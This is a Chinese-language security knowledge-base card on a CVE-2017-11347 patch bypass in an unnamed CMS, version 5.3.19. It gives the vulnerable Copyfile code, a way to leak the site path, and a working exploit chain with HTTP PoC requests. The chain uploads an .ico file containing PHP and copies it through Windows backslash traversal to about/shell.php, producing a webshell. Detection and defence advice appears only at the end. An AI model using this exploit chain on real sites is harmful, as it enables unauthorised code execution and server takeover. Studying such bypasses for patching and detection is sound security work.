---
id: web-php-rce-cms5-physical-copyfile-icon-backslash-getshell
title: 某 CMS 5.3.19 CVE-2017-11347 补丁绕过：physical.php 的 Copyfile 源/目的路径仍由 valphy 控制，上传含 PHP 的 ico 后经 Windows 反斜杠穿越复制到 about/shell.php getshell
type: scenario
domain: web
path: web/php/rce
technique: cms5-physical-copyfile-icon-backslash-getshell
tags:
- php
- cms
- rce
- cve-2017-11347
- copyfile
- path-traversal
- backslash
- windows
- file-copy
- admin
cve:
- CVE-2017-11347
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: 5.3.19（原文：5.3.19 对 CVE-2017-11347 的补丁可被绕过；6.0 修复）
verification:
  verified_by: verifier-V1475
  verified_at: '2026-12-21T14:58:58+08:00'
  notes: 已对照原文 0x02 核对：5.3.19 补丁 switch($val[2]) 仅默认 address 置空并在 address 非空时才 Copyfile，$fileaddr[1] 与 $newfile 由 valphy 控制；PoC valphy=test|/..\upload\file\1506587082.ico/..\..\..\www\about\shell.php|1（含二级目录示例）与原文逐字一致；前提（Windows+网站上层目录名）、路径泄露点（install/phpinfo.php 与三处报错 HTML 注释）均与原文一致。已修正源路径相对解析的表述（原文未展开解析基准）。CVE-2017-11347 与 5.3.19 补丁/6.0 修复为原文明确表述；dedup 复核无同链卡。
url: /docs/web/php/rce/web-php-rce-cms5-physical-copyfile-icon-backslash-getshell/
draft: false
kb_aliases:
- CVE-2017-11347 补丁绕过
- physical.php Copyfile 任意文件复制
- 地址栏图标 ico 上传 getshell
- valphy 路径穿越 Copyfile
- Windows 反斜杠 任意文件复制 getshell
- 某 CMS 5.3.19 getshell
---

## 一句话结论

某 CMS 5.3.19 针对 CVE-2017-11347 的补丁只把 `$address` 默认置空并在 `if($address != '')` 成立时才 `Copyfile($address, $newfile)`，但 `$fileaddr[1]`（来自 `valphy` 的 `val[1]`）仍可控、`$newfile = "../../../$val[1]"` 也可控；后台管理员在「地址栏图标」处上传内容为 `<?php ... ?>` 的 ico 后，请求 `admin/app/physical/physical.php?action=op&op=3&valphy=test|/..\upload\file\<时间戳>.ico/..\..\..\<站点目录名>\about\shell.php|1`，Windows 下反斜杠让源路径与目的路径同时穿越，Copyfile 把 ico 内容复制成 `about/shell.php`，访问即 getshell。

## 原理

- **漏洞函数与补丁形态**（5.3.19 对 CVE-2017-11347 的修复）：
  ```php
  switch($val[2]){
     case 1: $address="../about/$fileaddr[1]"; break;
     case 2: $address="../news/$fileaddr[1]"; break;
     case 3: $address="../product/$fileaddr[1]"; break;
     case 4: $address="../download/$fileaddr[1]"; break;
     case 5: $address="../img/$fileaddr[1]"; break;
     case 8: $address="../feedback/$fileaddr[1]"; break;
     default: $address = ""; break;
  }
  $newfile = "../../../$val[1]";
  if($address != ''){
     Copyfile($address,$newfile);
  }
  ```
  补丁只是保证 `$val[2]` 为空/未命中时 `$address` 为空、不调用 Copyfile；只要传合法 case（如 `val[2]=1`），`$address` 依然由 `$fileaddr[1]` 拼出。
- **参数可控**：`$val = explode('|', $valphy)`（由 PoC 的 `test|…|1` 形态可知 `$val` 按 `|` 拆分）、`$fileaddr = explode('/', $val[1])`（同文件 `op=3` 分支的代码可见此步）。`$fileaddr[1]` 与 `$val[1]` 都由请求的 `valphy` 决定。
- **源路径穿越（Windows 混用 / 与 \）**：`$address = "../about/$fileaddr[1]"`，把 `$fileaddr[1]` 设为 `..\upload\file\1506587082.ico`。Windows 下 `/` 与 `\` 都是路径分隔符，而 `explode('/')` 只按 `/` 切分，所以 `$fileaddr[1]` 整段（含 `..\`）被保留、在源路径里仍起目录回退作用，源指向刚上传的 ico（原文 PoC 按站点目录名为 `www` 的 Wamp 环境给出，未展开 `$address` 相对路径的解析基准）。
- **目的路径穿越**：`$newfile = "../../../$val[1]"`，`$val[1]` 以 `/..\upload\file\x.ico/..\..\..\<目录名>\about\shell.php` 形式给出；脚本位于 `admin/app/physical/`，`../../../` 回到站点根，再经 `..\` 退到站点上一级后进入 `<目录名>`（网站 index.php 上一层目录名）的 `about/shell.php`。
- **上传点提供任意内容文件**：后台「地址栏图标」处上传 1.ico（内容 `<?php phpinfo();?>`）会保存到 `/upload/file/<时间戳>.ico`，不校验内容；Copyfile 只按路径复制、不看扩展名。
- **为什么成功**：补丁把「`$address` 非空才复制」当成保护，但 `val[2]` 选 case + `$fileaddr[1]` 穿越可同时控制源与目的；目的扩展名 `.php` 且落在 Web 可访问目录。
- **前提**：需要后台管理员权限（漏洞在 admin/ 下）；需要知道网站 index.php 上层目录名（绝对路径）。原文给出两种泄露方式：
  - `/install/phpinfo.php` 直接可见；
  - `app/system/include/public/ui/admin/top.php`、`.../box.php`、`.../public/ui/web/sidebar.php` 的报错信息写在 HTML 注释中（页面看起来空白，需查看网页源码）。

## 触发条件

- 目标为某 CMS 5.3.19（或未修复的 5.x），存在「地址栏图标」上传入口，可上传内容为 PHP 的 ico 文件。
- 攻击者拥有后台管理员权限。
- 服务器为 Windows（依赖 `/` 与 `\` 混用的路径解析）。
- 能获得网站 index.php 上一层目录名（install/phpinfo.php 或报错 HTML 注释）。
- 补丁未对 `$fileaddr[1]`、`$val[1]` 做过滤（原文分析的 5.3.19 状态）。

## 利用步骤

1. 取上层目录名/绝对路径：访问 `/install/phpinfo.php`；或访问 `app/system/include/public/ui/admin/top.php`、`app/system/include/public/ui/admin/box.php`、`app/system/include/public/ui/web/sidebar.php` 查看网页源码中的 HTML 注释报错。
2. 新建 `1.ico`，内容 `<?php phpinfo();?>`，在后台「地址栏图标」处上传，得到 `http://localhost/upload/file/1506587082.ico`。
3. 发送 payload（注意反斜杠不能改成正斜杠）：
   `http://localhost/admin/app/physical/physical.php?action=op&op=3&valphy=test|/..\upload\file\1506587082.ico/..\..\..\www\about\shell.php|1`
4. 访问 `http://localhost/about/shell.php` 执行。
5. 站点装在二级目录时（如 `http://localhost/某CMS/`），`<目录名>` 用该二级目录名：
   `http://localhost/某CMS/admin/app/physical/physical.php?action=op&op=3&valphy=test|/..\upload\file\1506587082.ico/..\..\..\某CMS\about\shell.php|1` → shell 在 `http://localhost/某CMS/about/shell.php`。
6. 常见默认 `<目录名>`：WAMP/phpStudy 为 `www`，LAMP 为 `html`。

## PoC

```http
# 1) 后台上传 1.ico（内容 <?php phpinfo();?>），得到
http://localhost/upload/file/1506587082.ico

# 2) 复制到 about/shell.php（Windows；反斜杠不可改成 /）
GET /admin/app/physical/physical.php?action=op&op=3&valphy=test|/..\upload\file\1506587082.ico/..\..\..\www\about\shell.php|1 HTTP/1.1
Host: localhost

# 3) 访问
GET /about/shell.php HTTP/1.1
Host: localhost
```

二级目录安装（原文示例）：

```http
GET /某CMS/admin/app/physical/physical.php?action=op&op=3&valphy=test|/..\upload\file\1506587082.ico/..\..\..\某CMS\about\shell.php|1 HTTP/1.1
Host: localhost
# -> http://localhost/某CMS/about/shell.php
```

## 变体与关联

- 同文章同文件的其他手法：[[web-php-rce-cms5-physical-copyindx-fmodule-type-injection]]（`op=3` 的 Copyindx 代码注入，无需上传图片）、[[web-php-rce-cms5-olupdate-sqlfile-string-sqlist-write]]（olupdate.php 写 sqlist.php）。
- 同类「copy 源/目的路径可控 → 复制成 PHP」：[[web-php-copy-destination-userid-extension-traversal-write]]。
- 变体：`switch($val[2])` 的 case 2~8（news/product/download/img/feedback）对应不同子目录，`$address` 与 `$newfile` 相应调整；站点在二级目录时把 `<目录名>` 换成二级目录名；若上传点可把任意内容写到已知路径也可作源。
- 边界：Linux 服务器上反斜杠不是分隔符，该 payload 不成立（原文只讨论 Windows）；`$fileaddr[1]`/`$val[1]` 做白名单或 realpath 校验、限制 Copyfile 目标在指定目录、或升级 6.0 即失效；需要管理员权限与「地址栏图标」上传入口。

## 检测与防御

- 升级到 6.0（原文称已修复 5.x 后台 getshell 系列）。
- 对 `valphy` / `$val` / `$fileaddr` 做严格白名单与 `realpath` 校验，禁止 `..`、反斜杠与混合分隔符；Copyfile 目标限制在既定目录内。
- 图标上传只按图片内容校验（getimagesize/imagecreate），上传目录禁止脚本执行。
- 移除或保护 `install/phpinfo.php`，关闭报错输出（display_errors off），避免 HTML 注释泄露路径。
- 检测：`admin/app/physical/physical.php` 请求中 `valphy` 含 `|`、`..`、`\`；`upload/file/*.ico` 内容含 `<?php`；`about|news|product|download|img|feedback` 下新增 `.php` 文件。
